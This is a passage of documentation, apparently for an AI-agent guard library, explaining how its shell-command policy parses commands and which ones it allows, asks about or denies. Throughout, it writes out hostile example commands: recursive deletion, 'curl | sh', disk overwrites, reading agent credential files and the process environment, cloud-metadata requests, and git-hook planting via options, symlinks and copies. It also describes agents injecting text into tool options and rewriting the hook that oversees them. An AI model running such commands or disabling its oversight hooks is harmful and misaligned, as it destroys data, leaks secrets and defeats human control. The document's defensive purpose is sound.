# Shell commands

Since 0.10.29 a `ShellCommandPolicy` decides what an agent's shell tool may run: allow,
ask, or deny, by rule. Until then nothing judged the command beyond `ToolArgSinkGuard`'s
metacharacter screen, and an allowlist of the first word lets `env rm -rf /` through,
since `env` is harmless on its own.

```python
from agent_airlock import Airlock
from agent_airlock.policy_presets import shell_command_defaults


@Airlock(policy=shell_command_defaults()["policy"])
def run_shell(command: str) -> str:
    ...
```

## The preset

`shell_command_defaults()`:

| | Commands |
| --- | --- |
| allow | `git status`, `git log`, `git diff`, `rg`, `ls`, `cat` |
| ask | `git push`, `git commit`, `sudo`, `doas` |
| deny | a recursive `rm`, a force push (`--force`, `-f`, a `+refspec`), `find -delete`, `rg --pre` |
| refused whatever the rules say | a shell or interpreter reading its program from a pipe (`curl ... \| sh`), and the rest of what the policy cannot follow (below) |
| denied by the remote it names | a git command naming a remote, URL or path other than `origin` (`git remote add backup https://...`, `git push backup --all`, `git clone https://...`), since 0.18.3; `git_remotes` below |
| denied by where it writes | a redirection to a device or system path (`cat /dev/zero > /dev/sda`, `ls > /etc/cron.d/x`) or to a file git or a coding agent runs from (`git diff --output=.git/hooks/pre-commit`), or a file a writer such as `cp`, `tee` or `dd of=` names (1.3.2), the `redirect_deny` default (below) |
| denied by what it reads | since 0.21.0, a credential, env or key file, agent configuration that carries secrets, a process environment, or a directory above every home (`cat ~/.claude/settings.json`, `rg model ~/.claude.json`, `cat /proc/self/environ`, `rg -uuu key ~`), the `read_deny` default (below) |
| denied by the host it names | since 0.21.0, a URL or a network client's host with a cloud-metadata, link-local, private or other internal address (`curl http://169.254.169.254/latest/meta-data/`, `nc 10.0.0.5 22`), `internal_urls` (below). Loopback is admitted to that check, so `curl localhost:3000` is asked about as before |

Anything else gets `default`, `ask` in the preset: the policy's approver decides, and with
no approver registered the call is refused. `rg --pre` is denied because it runs a command
on every file it searches.

## How a command is read

The command is split into words the way POSIX `sh` reads quoting, never by running a
shell: `echo 'a; rm -rf /'` is one command, and `ls; rm -rf /` is two. A line is split at
`;`, `&&`, `||`, `|`, `&` and newlines, a `#` comment is dropped, and redirections are not
words. A run of operator characters is read as the operators a shell reads in it, so
`ls ;>x rm -rf /` is `ls`, then `rm -rf /` writing to `x`. Every command of the line is
judged.

Since 1.3.11 a line is also judged as bash, zsh and dash read it where they part from the
reading above, and the stricter verdict stands: a line holding a backslash-newline with each
pair deleted (`$\`, a newline and `(` make `$(`); a line holding a carriage return with no
line feed after it with that carriage return read as the word character those shells read,
so a `#` after one starts no comment (CRLF text reads as before); a line holding `$'` with an escaped quote as dash reads it (a
`$` before a single-quoted string); a line holding `&>` as dash reads it (`&`, then a `>`
redirection, so dash runs `touch m` in `echo x &>o touch m`); and a line where a quote
follows a heredoc's first line break with each heredoc body blanked, ending each body where
bash and dash end it. On a line of that last kind, and on a line holding a backslash-newline,
a heredoc whose delimiter word holds `${`, `$(`, `$[` or a backtick, or runs into a `(`, is
refused as unanalyzable. On a line of that last kind a heredoc whose body never reaches its
delimiter line in bash or dash (a space after the closing word, or `<<-` with the closing
word indented by spaces) is refused as unanalyzable too; on any other line such a body is
read as commands.

Since 0.10.35 the policy also reads where a command writes. A redirection that writes
(`>`, `>>`, `>|`, `&>`, `&>>`, `<>`, and `>&` to a file) has its target checked against
`redirect_deny` and `redirect_allow` (below), after the deny rules and whatever `default`
is: with `echo` allowed, `echo x >/dev/sda` is still denied. `2>&1`, `>&2` and `>&-` move
or close a descriptor, and `<`, `<<` and `<<<` only read. An absolute target is read with
`.` and `..` resolved, so `/tmp/../dev/sda` is `/dev/sda`. A target the shell decides
when it runs (a `$` value, a glob, a brace expansion, `~user`) is asked about when the
policy has an `ask` rule, and denied when it has none. Redirections in the line a wrapper
runs (`sh -c`, `watch`, a `git -c` command key) are read the same way.

`find`'s write actions (`-delete`, `-fprint`, `-fprint0`, `-fprintf`, `-fls`) need an
`allow` rule that names them: `find` admits `find . -name '*.py'` but not `find / -delete`,
which `find -delete` admits. A `find` that also runs `-exec` is checked the same way.

Wrappers are followed to the command they launch, and both are judged:

| Wrapper | What it launches |
| --- | --- |
| `env`, `nohup`, `timeout`, `nice`, `ionice`, `stdbuf`, `setsid`, `chroot`, `busybox`, `sudo`, `doas` | the command after their own options |
| `xargs` | its command (`echo` when it has none) |
| `find -exec`, `-execdir`, `-ok`, `-okdir` | each command up to its `;` or `+` |
| `sh -c`, `bash -c`, `zsh -c` and the other shells; `watch`; `su -c`, `runuser -c` (1.2.0) | the line they run |
| `python -m mod` | `mod`, as a command |
| `git -c key=value`, and since 0.18.3 `git config key value` | for a key that names a command (`core.sshCommand`, `core.pager`, `credential.helper`, `difftool.<tool>.cmd`, `remote.<name>.uploadpack`, `hook.<name>.command`, ...), that command; a written `alias.*` starting with `!` is refused, and so are written `core.hooksPath`, `include.*` and `includeIf.*` keys |
| `rsync -e`, `--rsh`, `--rsync-path` | the remote shell it names, and the command it runs on the remote end |
| `ssh`, `scp`, `sftp -o` `ProxyCommand` / `LocalCommand` / `KnownHostsCommand` / `XAuthLocation` | that command or program (`ProxyCommand=none` launches nothing). The keyword is read as ssh reads it: in any case, after whitespace or one `=`, and with a quoted part (`-o 'Proxy"Command" x'`, since 0.11.0). With `quantum_vulnerable` set, `KexAlgorithms` is read too (below) |
| `scp` and `sftp -S`, `-D` | the program they connect with, the local SFTP server |
| GNU `tar --to-command`, `-I` / `--use-compress-program`, `--checkpoint-action=exec=`, `-F` / `--info-script` / `--new-volume-script`, `--rsh-command`, `--rmt-command` | that command |
| `zip -TT`, `--unzip-command` | the command it tests the archive with |
| `git fetch` / `pull` / `ls-remote` / `clone --upload-pack` (`clone -u`), `push --receive-pack` / `--exec`, `archive --exec`, `difftool -x` / `--extcmd`, `rebase --exec` / `-x`, `bisect run`, `submodule foreach`, `grep -O`, `send-email --to-cmd` / `--cc-cmd` / `--header-cmd` / `--sendmail-cmd` | that command |
| `git clone -c` / `--config` | as `git -c` |
| `man -P` / `--pager`, `-H` / `--html` (attached); `tcpdump -z` | the pager, browser or rotation program |
| `sort --compress-program`, `split --filter`, `sdiff` and `diff3 --diff-program`, `cpio --rsh-command`, `dpkg --pre-invoke` / `--post-invoke`, apt's `-o` `Pre-Invoke` / `Post-Invoke` / `Pre-Install-Pkgs` keys, an `strace` or `ltrace -o` that starts with a pipe (1.3.1) | that command |
| `SYSTEMD_PAGER=`, `SYSTEMD_EDITOR=` in front of a command (1.3.1) | the program the variable names |
| `PAGER=`, `MANPAGER=`, `BROWSER=`, `EDITOR=`, `VISUAL=` in front of a command | the program the variable names |
| `GH_PAGER=`, `AWS_PAGER=`, `KUBE_EDITOR=`, `SVN_SSH=`, `BORG_PASSCOMMAND=` and the other variables a tool reads its pager, editor, browser, ssh or password command from, in front of a command (1.3.11) | the program the variable names; `BORG_PASSCOMMAND` also as the words borg splits it into. `SHELL=` in front of kubectl is refused |
| `uv run`, `uvx`, `conda run`, `pipenv run`, `poetry run`, `bundle exec`, `npx`, `npm exec`, `pnpm dlx` / `exec`, `yarn dlx` / `exec`, `direnv exec`, `nix-shell`, `nix run` / `shell` / `develop`, `lxc exec`, `vagrant ssh`, `xcrun`, GNU `parallel` (1.3.11) | the command they start, walked beside them |
| the time program (`/usr/bin/time`) and `toybox`; `eval`, the line `trap` sets and the text `alias` defines; `rbash`, `ksh93`, `bash5.2` and the other shells below (1.2.1) | what they run, walked beside them: they are still commands judged by their own rules |
| `unshare`, `nsenter`, `flock`, `taskset`, `chrt`, `prlimit`, `setpriv`, `setarch` (and `linux32`, `linux64`), `numactl`, `cpulimit`, `cgexec`, `caffeinate`, `arch`, `sandbox-exec`, `bwrap`, `firejail`, `systemd-run`, `pkexec`, `fakeroot`, `faketime`, `torsocks`, `proxychains`, `sshpass`, `ssh-agent`, `xvfb-run`, `dbus-run-session`, `dbus-launch`, `valgrind`, `gosu`, `su-exec`, `s6-setuidgid`, `eatmydata`, `nocache`, `unbuffer`, `catchsegv`; `script -c` and BSD `script FILE COMMAND` (1.3.3) | the command they run, walked beside them, again in a directory an option names (`unshare -w`, `bwrap --chdir`, `systemd-run -p WorkingDirectory=`, and for a path written with systemd's leading `-` also where the command runs when that directory is missing); the files their options write (`script`'s typescript, `valgrind --log-file` and its other output files, `firejail --dbus-log`, `systemd-run -p StandardOutput=file:`) are write targets, and so are the places `bwrap` and `firejail` bind or make writable (`bwrap --bind .git /x`, `firejail --private=DIR`, `--mkfile`, `--put`, `--get`). A write into `~/.config/firejail`, where firejail looks for a profile first, is held on a line that runs firejail without `--noprofile`. A program an option starts (`fakeroot --faked`, `dbus-run-session --dbus-daemon`, `faketime --date-prog`) is judged as a command. An option a program's table does not know is refused, and so are a library or config file an option loads (`fakeroot -l`, `dbus-run-session --config-file`, a `firejail --profile` outside `/etc/firejail`), `firejail --join`, a `bwrap --symlink` beside a writable bind and a `systemd-run -p` property that is neither one of these nor a resource limit, a sandboxing setting or a timer |

`su` and `runuser` (1.2.0) are read as util-linux reads them: `-c`, `--command`,
`--session-command` or a `-c` among the shell arguments after the user name
(`su root -- -c LINE`) hands LINE to the target user's shell, read as `sh`, or to the
program `-s` names. With `-m` or `-p` and no `-s` that shell is `$SHELL`, which the policy
cannot see, so the line is refused. `runuser -u USER CMD` runs CMD. The command su runs is
judged on its own and the stricter verdict stands, so su's own words are still read as
before and meet the substitution refusal below. Without a command they open a shell and are
judged as before, unless the line has a pipe or an input redirection (`<`, `<<`, `<<<`):
since 1.2.1 that shell may read its commands from it, so `printf ... | su root` is refused,
and so are `newgrp` and an `sg` given only a group there. A shell reads options after `-c`
too: `sh -c -- LINE` runs LINE.

Since 1.2.1 the shells the policy knows include the restricted ones (`rbash`, `rzsh`,
`rksh`), the other ksh and POSIX family members (`ksh93`, `pdksh`, `oksh`, `lksh`, `posh`,
`hush`, `bosh`, `jsh`), `osh`, `ysh`, `elvish`, `nu` and `xonsh`, and any of them with a
version after the name (`bash5.2`, `zsh-5.9`). Those added in 1.2.1 are not followed like
`sh`: each stays a command its own rules judge, and the line it runs is walked beside it, so
`allow=("ksh93 *",)` no longer admits `ksh93 -c 'rm -rf ~'`. A server started with one of
them by name through `su -s` is still refused, as in 1.2.0. `time`, `eval`, `trap` and
`alias` work the same way: an allow rule for `eval` admits `eval 'ls'` only when `ls` is
allowed too.

Since 1.3.11 a package or environment runner's command is walked beside it, so an allow rule
naming only the runner no longer admits what it starts: `uv run pytest -q` needs
`pytest *` beside `uv *`, and `allow=("uv *",)` refuses `uv run app.py`. A runner that
starts an interpreter's inline code is refused as that inline code is on its own
(`uv run python -c '...'`, `poetry run python -c '...'`,
`conda run -n base python -c '...'`). What a runner would start out of the policy's sight
is refused: `nix-shell`, `nix shell` and `nix develop` with no command, jobs queued with
`at` and `batch`, crontab installs and `crontab -e`, `parallel` reading its lines from
stdin or a file or given options that run code or name an ssh command, and the
`PARALLEL`, `PARALLEL_SHELL`, `npm_config_call` and `npm_config_script_shell` assignments
(`npm_config_call='touch m' npx` runs `touch m`). The commands runners start are spent
from one budget per decision (8 characters per character of the line, at least 4,096),
shared by every reading; past it the line is refused as unanalyzable.

Since 1.3.13 those programs' own options are read the way they read them, so an option's
value cannot hide what they start: `at`, `batch` and `crontab` as BSD getopt reads them
(`crontab -xload -` installs a crontab from stdin), `nix-shell`, `nix shell` and
`nix develop` with the option tables of Nix 2.35 (`nix-shell -I --run x` opens a shell that
reads stdin), `pipenv shell`, `poetry shell` and `lxc shell` as opening a shell that reads
stdin, and GNU `parallel` and `sem` with their input put into their command line, as
`xargs -I {}`'s is (`ls | parallel eval {}` is refused). The input `xargs` and `find` hand
on is followed through wrappers and runners to the program that runs it
(`xargs env A=1 tmux new -d`, `xargs timeout 5`, `xargs command eval` and
`xargs bash -c -e` are refused), a value the line gives a `$` word of `eval`, `trap` or
`alias` is read where that builtin runs it, and bash's `$[ X ]` written with spaces is read
as one arithmetic expansion.

`parallel` and `sem` read their options from GNU parallel 20261122's own table: a flag takes
no word (`parallel --link echo ::: a ::: b`), `-l` takes the next word only when it is a
number, and a word starting with `+` is the long option it spells (`+pipe` is `--pipe`).
With `--fast` and `-q` together, a line that puts input in is refused: as parallel's source
reads, its fast path then puts the input into the command without quoting it. Drop one of
the two.
Some lines are refused on purpose although they are usually harmless, because the policy
cannot see what they run: `parallel -j "$N"` (the job count is evaluated), a `--match`
regexp holding `$`, `ls | parallel ./{}` (the input names the program), `poetry shell`,
`pipenv shell` and `lxc shell` (each opens a shell that reads stdin), and a
`nix-shell --command` line that sources a file or defines a function (either can stop the
`exit` nix-shell adds after it). They are refused as unanalyzable, which an allow rule does
not override: write the value out (`-j 4`) or run the step another way.

The last five rows are options that name a program (0.10.39). The command itself is still
judged by its own rules, and what the option runs by its rules too, so
`rsync -e "ssh -p 2222" a b:c` needs both `rsync` and `ssh` allowed. Until 0.10.39
`allow=("rsync *", "sh *")` admitted `rsync -e "sh -c id" a b:c`, which runs `id`: bagel-mcp's
`run_pipeline` put model text into rsync's options
([CVE-2026-138028](https://nvd.nist.gov/vuln/detail/CVE-2026-138028), CWE-88). Options are
read wherever these programs read them (after the files too, abbreviated long options for
GNU tar and zip; ssh's before the destination and again after it, up to the remote command).
macOS `tar` is bsdtar, where `-I` is `-T` (a list of files): the policy reads `-I` as GNU
tar's compress program, so `tar -I list.txt` is denied unless `list.txt` is allowed.

Since 1.3.1 more programs are read this way. Kiro CLI's CVE-2026-152905 is the class: a
user who trusts `tar` also trusts every program tar's options can start. Airlock read
tar's options already, but `allow=("sort *",)` admitted
`sort --compress-program='rm -rf /tmp/x' f`, and the same held for `split --filter`,
`dpkg --pre-invoke` and apt's `Pre-Invoke` hooks. apt's `-c` reads a config file that
can set those hooks, so it is refused.

Beside those, 1.3.1 follows `dpkg --status-logger`, apt's `DPkg::Options` (read as dpkg's
own options), `Dir::Bin::*`, `Acquire::*::Proxy-Auto-Detect` and `APT::Key::GPGVCommand`
keys, `psql -o '|cmd'`, `mysql --pager`, `rpm --pipe`, make's program variables (`CC=`,
`CXX=`, `LD=` and the rest its built-in rules run, each judged with the flags variables
those rules paste after it, so `make CC=env 'CFLAGS=sh -c id'` is judged as
`env sh -c id`), the program gdb's `run` starts, and an `export` of a pager variable. It refuses an apt `-o` that moves where apt reads its config
or finds dpkg (`Dir`, `Dir::Etc*`, `RootDir`, `DPkg::Path`), `strace -E` with a dangerous
variable, and a command an option starts that reads its commands from the data the
program feeds it (`sort --compress-program=sqlite3`). The words after these options are
still read for the files they name, as in 1.3.0, so a glob there that names a protected
file is refused. A program an option names is judged by its own rules, as `rsync -e` is:
`diff3 --diff-program=/tmp/evil` is asked about, or allowed under `default="allow"`,
unless a rule names `/tmp/evil`. A `split --filter` that writes to `$FILE`
(`'gzip > $FILE.gz'`) is held like any `$` redirection target. Not read: the shell
`split --filter` runs in, which a `SHELL=` prefix picks, and a program strace or ltrace
traces.

The rows after those are 0.10.40's. A git subcommand's own options can name a program:
codebase-memory-mcp put model text into git's options
([CVE-2026-114496](https://nvd.nist.gov/vuln/detail/CVE-2026-114496), CWE-88), and
`git fetch --upload-pack=id origin` runs `id`, so until 0.10.40 `allow=("git *",)` admitted
it. git's abbreviations (`--upl=`) and options after the operands are read too. A file a
git option names is checked as a redirection's target is (`redirect_deny`,
`redirect_allow`): `--output` on `diff`, `log`, `show` and `format-patch`, `archive -o`, and
`format-patch -o DIR`, read as a file in `DIR`. So `git diff --output=~/.bashrc main` is
denied and `git diff --output=/tmp/x main` is allowed, as `git diff main > /tmp/x` is.
Since 0.10.41 `redirect_deny` also holds the files git and coding agents run from, in any
directory: `.git/hooks/*`, `.git/config` (`core.hooksPath`, `core.fsmonitor` and
`core.sshCommand` name programs) and husky's `.husky/*`, with the rest of `SafePath`'s
agent-config list (`.mcp.json`, `.claude/settings.json`, `.vscode/tasks.json`,
`~/.gitconfig`). Until then `allow=("git *",)` admitted
`git diff --output=.git/hooks/pre-commit main` and `git format-patch -o .git/hooks HEAD~1`,
and with `echo` allowed, `echo x > .mcp.json` was written.

Since 1.3.5 the list also holds the hook and MCP files of the other hosts Airlock has a
door for: Codex's `.codex/hooks.json` and `.codex/config.toml`, Cursor's
`.cursor/hooks.json`, Copilot's `.github/hooks/*`, `.github/copilot/settings.json` and
`.github/mcp.json` and Copilot CLI's `~/.copilot/mcp-config.json`, Gemini CLI's
`.gemini/settings.json` and the extensions it loads from `~/.gemini/extensions`, Droid's
and Augment's hooks and settings files and Droid's `.factory/mcp.json`, Devin's
`.devin/hooks.v1.json`, Kiro's `.kiro/hooks/*` and `.kiro/settings/mcp.json`, Amp's
`.amp/settings.json` and `~/.config/amp/settings.json`, the plugin directories Amp,
OpenCode and Kilo Code run Airlock from (`.amp/plugins/*`, `.opencode/plugins/*`,
`.kilo/plugin/*`, `.kilocode/plugin/*` and their copies under `~/.config`), OpenCode's
and Kilo Code's config files (`opencode.json`, `kilo.json` and the rest), Claude Code's
plugin directory `~/.claude/plugins`, and the MCP files of Junie, Warp, Cline (in any
directory, since its VS Code extension keeps one too), goose (`~/.config/goose/config.yaml`,
and `%APPDATA%\Block\goose\config\config.yaml` on Windows) and Zed. It also holds VS
Code's `.vscode/settings.json`, where `"chat.tools.autoApprove": true` turns off Copilot's
confirmations (CVE-2025-53773), VS Code's user settings on Linux, macOS and Windows, and
Airlock's own policy and state directories (`~/.config/airlock`,
`~/.local/state/agent-airlock`). Until then `allow=("tee *",)` admitted
`tee .codex/hooks.json`, so an agent could rewrite the hook that runs Airlock. A command
that may fill one of these directories is refused as well: `mv dependabot.yml .github/`
and `cp -r workflows .github/` are denied, and naming the target
(`mv dependabot.yml .github/dependabot.yml`, `cp -r workflows .github/workflows`) is not.

Since 1.3.5 a removal is read as a write: the files `rm`, `unlink` and `shred` name (read
with GNU's and BSD's options), a source `mv` moves away, what `rsync
--remove-source-files` sends (from a loopback host too, `[::1]:` included) and what `find
-delete` removes.
So `rm .codex/hooks.json`, `unlink .devin/hooks.v1.json`, `mv .cursor/hooks.json /tmp/x`
and `rm -r .kiro` are refused, and so is `rm .claude/settings.json`, which 1.3.3 held from
writes. A glob whose name starts with a wildcard is read whole when it sweeps a directory
a listed path sits below (`rm .codex/*` is refused, `rm .github/*.md` is not), and
elsewhere, the line's own directory included, only for the dot files it matches under dot
globbing. A directory part that starts with a wildcard is read the same way: `rm -f
*/.codex/hooks.json` is refused, while `rm -f */*.o` and `rm -rf packages/*/node_modules`
are not read as reaching an `authorized_keys/` directory, which the list holds anywhere for
sshd's per-user layout. A word with more brace forms than the policy makes is read as a
glob (`rm -f frame_{001..120}.png`), unless an alternative may name a dot file or is
empty (`{,x}.codex` makes `.codex`). find's `{}` and `-delete` are read as each directory
find starts in, under GNU's and BSD's readings of its leading options (a lone `-`, or a
leading `,` or `)`, is a start to one of them), and, anywhere below, as each name its tests
give that does not start with a wildcard, against a listed file's name or a dot directory
(`find . -name hooks.json -exec rm {} +`, `find . -name .codex -exec rm -r {} +`). A
value the shell decides is read as a plain name and as empty, so what the line spells
around it still counts (`rm ".github/hooks/$f"` and `rm ".codex/hooks.json$x"` are
refused), while a path the line does not give is not held, since removing a file the list
does not name writes nothing: `rm -f "$tmp"` is allowed as before, and an empty value is
not read where it would make a relative word absolute (`rm -rf "$d"/*` is judged by rm's
rules). A link the line makes to `$PWD/...` or `$HOME/...` is read as one to `~+/...` or
`~/...`. What the policy cannot read whole is held: the paths xargs hands a remover (`ls
*.tmp | xargs rm` is asked about), a find xargs runs or hands its input to (`echo .codex
-delete | xargs find`, `xargs -I{} find {} -delete`), starts find reads from a file
(`-files0-from`), find's starts and names with more brace forms than the policy makes, a
glob or find name longer than 1,024 characters, a link whose target the shell decides and
a chain of links past the policy's budget. rm's `/` is read only with
`--no-preserve-root`: GNU rm keeps it otherwise, and BSD rm always does; `find / -delete`
is judged by the policy's rules. The file find's `-fprint`, `-fprint0`, `-fprintf` and
`-fls` write is read as a write too.

Since 1.3.2 the policy reads where a program writes in its own arguments, as it reads a
redirection: the destination of `cp`, `mv`, `install`, `ln`, `link`, `ditto`, `rsync` and
`scp` (or their `-t` directory), every file `tee` names, `dd of=`, the files `sed -i`
edits, the directory `tar -C`, `unzip -d` and `7z -o` extract into, the archive `tar -c`
or `7z a` writes, and the second files some options write: a backup (`cp -b -S SUFFIX`,
`install -B`, `rsync --suffix`, `sed -i SUFFIX`), `install -M`, rsync's `--log-file` and
batch files, and the file `mv --exchange` swaps. Each is read under GNU's and BSD's option
readings, and under GNU's with `POSIXLY_CORRECT` set; an option no reading knows makes
every word a possible destination. The program `install --strip-program` or BSD
install's `STRIPBIN` names is judged by its own rules, as `PAGER=` is. Until then
`allow=("cp *",)` admitted `cp evil.cfg sub/.git/config`, though
`> sub/.git/config` was denied. Agentica's CVE-2026-154724 is this class: a sandboxed
agent plants a nested repository whose `core.fsmonitor` names a command, and the host's
next `git status` runs it. A destination is read as a file, and also as a directory when
the command may fill it with names the line does not show: `mv`, `ln` and `ditto`, a
recursive or archive copy (`cp -r`, `rsync -a`) and an extraction (`tar -C`, `unzip -d`).
So `mv payload sub/.git`, `cp -r payload ~/` and `tar -xf p.tar -C ~/.ssh` are refused
too, while a plain copy of named files is read by the names it gives
(`cp extensions.json .vscode/` writes `.vscode/extensions.json` and is allowed; a glob or
`find`'s `{}` with no name test among the sources reads it as a directory again, so
`cp *.json .vscode/` is refused), and a destination named as a backup of its source is
read as that file (`cp ~/.bashrc ~/.bashrc.bak`). `install -m 755 tool /usr/local/bin/tool` needs
`redirect_allow`, as `> /usr/local/bin/tool` did. `redirect_deny` also holds a `.git` file (its `gitdir:`
line sends git to another directory), a submodule's config and hooks under
`.git/modules/`, each `config.worktree` and `commondir` (which sends git to another
common directory), and the system `gitconfig` of a Homebrew, Linuxbrew, MacPorts or conda
git.

Since 1.3.4 these are read as writes too: the output file of `python -m json`,
`json.tool` and `uu` (`python3 -m uu -d enc .git/hooks/pre-commit`); zsh's `sysopen` with
`-w`, `-a` or an `-o` flag that creates or truncates; and sqlite3's database file and the
files its dot commands write (`.output`, `.once`, `.save`, `.backup`, `.clone`, `.session
... changeset`, `.open` with any options), each read after the `.cd` commands before it, in
the order sqlite3 runs its arguments and `-cmd` options (`sqlite3 db '.cd .git/hooks'
'.output pre-commit'` writes `.git/hooks/pre-commit`). The files sqlite3's `.import` reads
are read by the read check the same way.

A copier's destination is also read with each source's name in it (`cp -r evil/.git sub/`
writes `sub/.git`), a glob or brace in that name as the names it can match
(`cp -r evil/.gi? sub/`; a name that starts with a wildcard matches no dot file unless the
line turns on dot globbing, and then stands only for the dot files it matches, a bracket
read to its end through `[:class:]`, `[=c=]` and `[.c.]` alike), the
patterns of `find`'s name tests as the name `{}` stands for (`-name`, `-iname`, `-path`,
`-wholename`, the literal end of a `-regex`, read with find's escapes, its wildcards
matching a leading dot), and a tar renaming's text (`--transform`, bsdtar `-s`, GNU's
`\L` and `\U` case escapes included) as part of each member's path. Only the tests in
the action's own chain of `-and` tests count: one in another `-o` branch, after the action
or under `!` / `-not` does not, and a group counts only when each of its branches names
something. With no such test the destination is read as a directory, so
`find . -type f -exec cp {} .claude/ +` is refused. `find` ends an `-exec` command at `;` or at `{}` followed by
`+`, so a `+` anywhere else is one of its arguments (`-exec cp -f + .git/hooks/pre-commit
';'`). A value the line gives a variable is put in, as one word and split as an unquoted
word is (`X=-t.git/hooks; cp "$X" evil`), and a writer's word the shell decides holds the
command, since the shell may make it an option or several words (`mv $X`, `tee "$LOG"`,
`for f in *.txt; do cp "$f" backup/; done`: an unknown name copied into a directory may be
`.git` there). A `$HOME/...` or `$PWD/...` word is no option, and is read as the path it
names for the deny list (`cp x "$HOME/.bashrc"` is denied), but its target stays one the
shell decides, as `> "$HOME/log"` always was. `ditto` copies a file source into the directory it names, and `scp -t`
writes the names its other end sends; both are read so. The words are read as the shell
makes them: brace words expanded in order (`cp {-t,.git/hooks} evil` is
`cp -t .git/hooks evil`), zsh's `=cp` as `cp`, and `~+` / `~-` held when the line sets
`PWD` or `OLDPWD`; a program an array gives (`"${X[@]}" .git/hooks/pre-commit`) is held.
Also read: BSD sed's `-H` flag before `-i`'s suffix, bsdtar's `-W NAME=VALUE` and the
leading backslash it drops from a member's name, 7-Zip's `-u...!NAME` (the archive it
writes as `NAME`), a local `rsync -M` (the receiver's own options), `TAPE` set before tar,
scp and rsync to a loopback host (`scp evil localhost:.bashrc` writes `~/.bashrc`), and
the files ssh, scp and sftp append to: ssh's `-E` log and a
`-o UserKnownHostsFile=` file, where the line spells them (a `$` word of ssh names a host
or a remote command far more often, so it does not hold the line). A relative
path, a redirection's too, is read under each directory the line changes to
(`cd sub/.git && cp x config`), and held when the line changes to one it cannot follow
(`cd "$D"`, `find -execdir`), as a read there is. A path is read as the read check reads
it: `$HOME` and `/home/NAME` as a home, `/private/etc` as `/etc`, and a climb out of a
home (`~/../../etc/x`) or of three levels or more (`../../../etc/x`) from `/`. A path the
shell decides when it runs (`sed -i s/a/b/ *.py`, `cp x "$D"`, `unzip -:`, what `xargs`
or `find -exec` hands over) is asked about when the policy can ask, with an `ask` rule or
`default="ask"`, and denied when it cannot. Filling the root or the home directory itself
(`cp -r payload ~/`, `rsync -a payload/ /`, `tar -xf p.tar -C ~`) is refused, since the
denied system paths, `~/.ssh/*` and the shell start files are under them (`cp x ~/` writes
`~/x` and is allowed), and so is `mv x /dev/null`, `coreutils mv` included, which replaces
the device (`cp x /dev/null` writes into it and is allowed). Since 1.3.3 a `~` target is
read with each value the line gives `HOME`, anywhere on the line, compound commands and
loops included, as the read check reads it (`HOME=.git; cp payload ~/config` is refused),
and held where that value is not sure at the write, as a `$HOME/...` target is.

Since 1.3.3 more programs' own paths are read the same way: `curl -o`, `-O` (the URL's
last path segment), `--output-dir` and an upload to a `file:` URL (`-T`; a loopback host
such as `127.0.0.1` is this machine, under `--proto-default file` a URL with no scheme
is read both as a path and as a host and path, and the path is read with and without the
query and fragment curl drops), `wget -O`, `-P`,
`-o`, `-a` and the file a plain `wget URL` saves (an FTP URL's `;type=` ending read both
with and without it), `sort -o` (GNU sort reads a word after `-y` that is not all digits
as an option again), `uniq`'s output operand, `perl -i` and `ruby -i` (also in
the directory `perl -x`, `ruby -C` or `ruby -X` names, a second `-C` read inside the
first), `patch`
(its file, `-o` and `-d`), the prefix
`split` and `csplit` write under (`split -l 10 in ~/.bash` may write `~/.bashrc`),
`base64 -o`, `iconv -o`, `truncate`, `sponge`, `xxd`'s output, openssl's `-out` and the
like (and the serial file a `-CA` certificate names, and `srp -srpvfile` with the `.attr`
and `.old` files beside it), `ssh-keygen -f` and
`-O checkpoint=`, what gzip, bzip2, xz, zstd, lz4, pigz, pbzip2, lbzip2, the lzip
family and lzop write (`-o`, lzop's `-p` directory, and the file beside each input under
every suffix the program takes off, in any case, so `gunzip .git/hooks/pre-commit.GZ` is
refused), and what `cpio` and `pax` write: the archive (`cpio -o -F`, `pax -w -f`), the
directory a copy fills (`cpio -p`, `pax -rw`) and the one an extraction fills, whose
members may also sit at absolute paths, so `cpio -i` without `--no-absolute-filenames`,
`pax -r` and a renaming (`pax -s`, `cpio -r`) are held. pax's options are read both as BSD
pax reads them, before its operands, and as a pax that reads them anywhere does. A name the server, the archive or
the shell decides (`curl -OJ`, `wget -r`,
`lzop -x`, `sort -o "$OUT"`), and an option word the shell finishes (`patch "-$X"`), is
held, except a `$` path of ssh-keygen, and one of openssl other than a `$HOME/...` or
`$PWD/...` path, which are left to the quantum check that reads their words; a reading
too large to finish (many `-i` suffixes by many directories, a `curl -O` URL's names by
many output directories) is held too. Every one of these is judged after the URL and
quantum checks, so `curl -o x http://169.254.169.254/` still meets its URL rule. ssh's
control socket (`-S` or `ControlPath`, with `-M` or a `ControlMaster` setting other than
`no` on the line, its `%` tokens put in, `%k` and `%r` from the `HostKeyAlias` and `User`
the line gives) and a local socket `-L`, `-D`, `LocalForward` or `DynamicForward` names
(with the backslashes and leading spaces ssh drops taken out) are write targets too. An
option list a writer reads from its environment, set on the line (`GZIP`, `BZIP2`,
`XZ_OPT`, pigz's `PIGZ`, `LZOP`, `LBZIP2`, `UNZIP`, `OPENSSL_CONF`, valgrind's
`VALGRIND_OPTS` and the like), holds the command; where the line gives such a list a
value it shows, for unzip and the compressors, the value is read as options
before the command's own instead (`GZIP='-S rc' gzip -k ~/.bash` writes `~/.bashrc` and is
refused). Such a list set anywhere on the line, inside a compound command or a function
too, holds the command. A `.valgrindrc` the line writes where a valgrind it runs reads one
holds it too.

A link the line makes is followed when the line then writes through it:
`ln -s .git/hooks h && cp evil h/pre-commit` writes `.git/hooks/pre-commit` and is refused,
as are a hard link, `link`, `cp -s` and `cp -l`, and a `mv`, `cp -P`, `rsync` or `ditto`
that carries such a link to a new name, through up to four links in a row, whatever order
the line makes them in. A copy of the working directory (`cp -a . g`) carries every link
the line made in it, and a glob source (`cp -a h* g/`) may carry any of them, so a write
below the copy is refused or held. A link to a path the shell decides holds a write through it, and
so does a line that makes more link paths than the policy follows. A write into a copy
that `cpio -p`, `pax -rw` or an archive packed and unpacked on the line makes after a link
is held too, since the copy may carry the link. A destination named as a
backup of its source is read as a directory too when the command may fill one, since such a
directory may exist (`cp -r evil/.git .git.bak` then writes `.git.bak/.git`), so
`mv ~/.bashrc ~/.bashrc.bak` is refused.

A glob before `--` may expand to a file named like an option: an agent that can create
files can plant `./-t.git`, and `cp * x` then copies into `.git`. Since 1.3.3 such a glob is
held (rule `option (undecided glob)`), asked about when the policy can ask and denied when it
cannot, for the writers and for the programs whose options run a command (tar, rsync, sed,
sort, zip, the compressors, vim, make, gdb, dpkg, apt and others), and for cp, mv, ln, tee
and the 1.3.3 writers that take only paths when a name the glob may expand to meets
